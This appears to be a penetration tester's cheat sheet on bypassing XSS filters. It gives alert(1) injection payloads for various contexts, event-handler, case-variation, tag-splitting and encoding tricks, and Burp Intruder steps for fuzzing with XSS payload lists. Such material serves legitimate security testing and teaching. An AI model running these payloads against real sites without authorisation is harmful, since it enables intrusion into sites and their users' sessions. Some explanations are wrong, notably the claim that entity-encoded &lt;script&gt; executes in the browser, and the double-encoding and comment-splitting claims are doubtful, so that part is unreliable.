# XSS - Bypassing Security

## Bypassing Single-Quotes Filtering

When the app escapes or strips single quotes, standard `'` payloads fail. The bypass depends on the injection context.

### In a JS string delimited by double quotes

```javascript
var x = "USER_INPUT";
// Single quotes aren't relevant — use double quotes
Payload: "; alert(1);//
```

### HTML attribute with double quotes filtered but single allowed

```html
<input value='USER_INPUT'>
Payload: ' onmouseover='alert(1)
```

### Using HTML entities

```
&apos; → ' in some contexts
&#39;  → '
&#x27; → '
```

Some filters strip literal `'` but don't decode HTML entities before checking.

### Template literals (backticks)

```javascript
var x = `USER_INPUT`;
Payload: `; alert(1);//
```

Backticks create template literals — no single or double quotes needed.

### Using `String.fromCharCode`

```javascript
// No quotes needed at all
alert(String.fromCharCode(88,83,83))
// Or:
eval(String.fromCharCode(97,108,101,114,116,40,49,41))
// = eval("alert(1)")
```

---

## Bypassing Advanced Filtering

### When `<script>` is filtered

```html
<!-- Event handlers — no script tag needed -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

<!-- Anchor with javascript: protocol -->
<a href="javascript:alert(1)">click</a>

<!-- Object/embed tags -->
<object data="javascript:alert(1)">
```

### When angle brackets `<>` are filtered

```
# If input lands inside an existing tag attribute:
" onmouseover="alert(1)    ← no < or > needed
" onfocus="alert(1)" autofocus
```

### Case variations

```html
<ScRiPt>alert(1)</ScRiPt>
<SCRIPT>alert(1)</SCRIPT>
<sCrIpT>alert(1)</sCrIpT>
```

### Tag splitting

```html
<scr<script>ipt>alert(1)</scr</script>ipt>
```

If the filter removes `<script>` once, the broken tag reconstructs after removal.

---

## Bypassing Server-Side Filtering

Server-side filters are applied before the response is generated. They may check for specific strings in the input.

### Double URL encoding

```
%253Cscript%253E   → server decodes once → %3Cscript%3E → renders as <script>
```

The server decodes `%25` to `%`, giving `%3C` — which the filter doesn't match. The browser then decodes `%3C` to `<`.

### HTML encoding

```
&lt;script&gt;    → rendered as: <script>
```

If the filter checks the raw input but the HTML is rendered by the browser — the browser decodes entities and executes.

### Unicode encoding

```
\u003cscript\u003e   → JavaScript unicode: <script>
```

Works if input lands in a JavaScript string context.

### Comments breaking keywords

```html
<scr<!-- comment -->ipt>alert(1)</scr<!-- comment -->ipt>
```

Browsers sometimes parse this as `<script>` while WAF/filters don't.

---

## Bypassing Extreme Filtering with Burp Intruder

When I don't know which specific filter is in place, use Burp Intruder to fuzz with a comprehensive payload list.

### Setup

```
1. Intercept the vulnerable request
2. Send to Intruder (Ctrl+I)
3. Positions tab → clear all → mark the injection point: §PAYLOAD§
4. Payloads tab → Payload type: Simple list
5. Load: /usr/share/seclists/Fuzzing/XSS/XSS-Jhaddix.txt
   Or:  /usr/share/seclists/Fuzzing/XSS/XSS-BruteLogic.txt
6. Start attack
```

### Identifying successful payloads

```
After attack completes:
- Sort by Response Length — different length = different behavior
- Or search Response for "alert" / the payload string
- Or add a Grep Match for "alert" or "XSS" to flag firing payloads
```

### Burp Intruder attack types

| Type | Use |
|---|---|
| Sniper | One payload list, one position |
| Battering Ram | Same payload in all positions simultaneously |
| Pitchfork | Multiple lists, one item from each per request |
| Cluster Bomb | All combinations of multiple payload lists |

For XSS filter bypass, **Sniper** with a large XSS payload list is the standard approach.

---


_@kayShahbaaz (kayn0x)_
